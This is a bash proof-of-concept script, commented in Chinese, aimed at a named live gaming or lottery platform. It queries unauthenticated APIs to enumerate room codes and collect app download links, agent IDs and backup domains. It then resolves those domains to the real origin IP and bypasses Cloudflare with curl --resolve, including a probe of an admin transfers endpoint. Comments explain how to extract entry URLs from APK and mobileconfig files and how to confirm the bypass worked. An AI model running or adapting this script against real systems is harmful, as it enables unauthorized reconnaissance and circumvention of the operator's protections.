#!/usr/bin/env bash
# ============================================================================
# 目标: https://game.poppnmtm.xyz  （多租户「房间」式平台玩家端）
# 漏洞: /api/public/room-info 与 /api/public/entry-lines 完全未鉴权
#   - room-info 按 room_code 返回: 房名、前端主域名(nav_page.domain)、APK/IPA 下载地址、
#     客服 agent_id、支付/玩法开关(crypto_enabled / preset_draw_enabled) 等
#   - entry-lines 返回该房间 10 条备用接入域名(鬼域名)
#   - 上述域名与主域名 A 记录收敛到同一真实源站 IP
#     => curl --resolve 直连该 IP 可绕过 Cloudflare，直达业务层
# 性质: 只读 GET，无破坏性；admin 侧只做一次无凭据只读探测，禁止写操作
# 前置: 公网可达；无需账号/token/短信/图形码
#       room_code 来源: APK 的 assets/capacitor.config.json -> server.url；
#       公开下载页；或同族域名首页 JS 里的 ROOM 常量
# 入口发现（Capacitor 壳 APK / mobileconfig，可选前置）:
#   curl -sSL -A "<mobile UA>" -o x.apk <appdl-url>; unzip -q x.apk
#   -> assets/capacitor.config.json 的 server.url / appendUserAgent
#   -> assets/public/index.html 常残留 ROOM_URL 注释
#   dex 为纯壳时 strings classes*.dex | grep -E "https?://" 只出框架地址，属正常
#   mobileconfig: openssl smime -inform DER -verify -noverify -in x.mobileconfig -out inner.plist
#   再用 plistlib 遍历，webClip 只看 URL/Label，VPN/Proxy payload 才看内网
# ============================================================================
set -u

BASE="${1:-https://game.poppnmtm.xyz}"
ROOMS="${2:-957955 815920 255508 602668 923925 660059}"
UA='Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36 LotteryShell/1'
TMP="$(mktemp -d)"; trap 'rm -rf "$TMP"' EXIT

FIRST="${ROOMS%% *}"

echo "== 1) room-info 未授权（单房间最小验证） =="
curl -sk -A "$UA" "$BASE/api/public/room-info?room_code=$FIRST" \
     -o "$TMP/first.json" -w 'HTTP %{http_code}  %{size_download}B\n'
head -c 800 "$TMP/first.json"; echo

echo
echo "== 2) room_code 枚举 + entry-lines 收集线路域名 =="
: > "$TMP/hosts.txt"
for rc in $ROOMS; do
  body="$(curl -sk -A "$UA" "$BASE/api/public/room-info?room_code=$rc")"
  printf '%s' "$body" > "$TMP/room_$rc.json"
  mark="$(printf '%s' "$body" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
except Exception:
    print("non-json"); raise SystemExit
print(d.get("room_name") or d.get("msg") or d.get("code") or "field?")' 2>/dev/null)"
  printf '%-8s room-info -> %s\n' "$rc" "${mark:0:80}"

  curl -sk -A "$UA" "$BASE/api/public/entry-lines?room_code=$rc" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
except Exception:
    raise SystemExit
for ln in d.get("lines") or []:
    h = (ln.get("host") or "").strip()
    if h:
        print(h)' >> "$TMP/hosts.txt"
done
sort -u "$TMP/hosts.txt" -o "$TMP/hosts.txt"
echo "-- 去重后线路域名: $(wc -l < "$TMP/hosts.txt") 条"
head -3 "$TMP/hosts.txt"

echo
echo "== 3) 线路域名解析 -> 真实源站 IP =="
while read -r h; do
  printf '%-58s ' "$h"
  getent hosts "$h" 2>/dev/null | awk '{print $1}' | head -1
done < "$TMP/hosts.txt" | tee "$TMP/resolve.txt"
IP="$(awk 'NF==2{print $2}' "$TMP/resolve.txt" | sort | uniq -c | sort -rn | head -1 | awk '{print $2}')"
echo "收敛 IP: ${IP:-<none>}"

echo
echo "== 4) --resolve 直连该 IP：判据（无 cf-ray / 返回业务 JSON） =="
[ -n "${IP:-}" ] || { echo "无解析结果，换房间或换 BASE 重试"; exit 0; }
D="${BASE#https://}"; D="${D%%/*}"

echo "-- game 域公开接口"
curl -sk -A "$UA" --resolve "$D:443:$IP" -D "$TMP/h1" -o "$TMP/b1" \
     "https://$D/api/public/room-info?room_code=$FIRST"
grep -iE '^(HTTP/|server:|cf-ray:)' "$TMP/h1" || true
head -c 200 "$TMP/b1"; echo

echo "-- admin 域（期望业务层 401 JSON，而非 CF 拦截页；只读一次）"
curl -sk -A "$UA" --resolve "admin.$D:443:$IP" -o "$TMP/b2" \
     -w 'HTTP %{http_code}  %{size_download}B\n' \
     "https://admin.$D/api/v1/admin/tp/transfers?status=0"
head -c 300 "$TMP/b2"; echo

# ============================================================================
# 判据（必须同时成立）
#  1) room-info 无 token 返回 200，JSON 含 room_name / nav_page.domain / apk_url / agent_id；
#  2) 换 room_code 返回不同域名集合，非法 code 返回 room_not_found/404 -> 枚举 oracle 成立；
#  3) entry-lines 无 token 返回 lines[] 多条 host；
#  4) 这些 host 收敛到同一非 CF IP -> 该 IP 为真实源站；
#  5) --resolve 该 IP：game 域返回业务 JSON 且无 cf-ray；admin 域返回业务层 401 JSON
#     而不是 Cloudflare 拦截页 -> CF 的 IP 级限流/验证码整体旁路成立。
# 失败/假阴性常见原因
#  - room_code 不属于本实例（ROOM001/100001 实测为 room_not_found）；
#  - 前置 WAF 对空 UA 直接 403，需带移动端 UA；
#  - 某房间线路域名已下线（DNS 无解析），换另一房间的 lines 再试；
#  - --resolve 到错 IP 会拿到 CF 证书或 1020 页，务必看响应头无 cf-ray 再判定；
#  - admin 子域可能不在该 IP 的 vhost 上，404/默认页属正常，改用 game 域业务接口验证旁路。
# ============================================================================
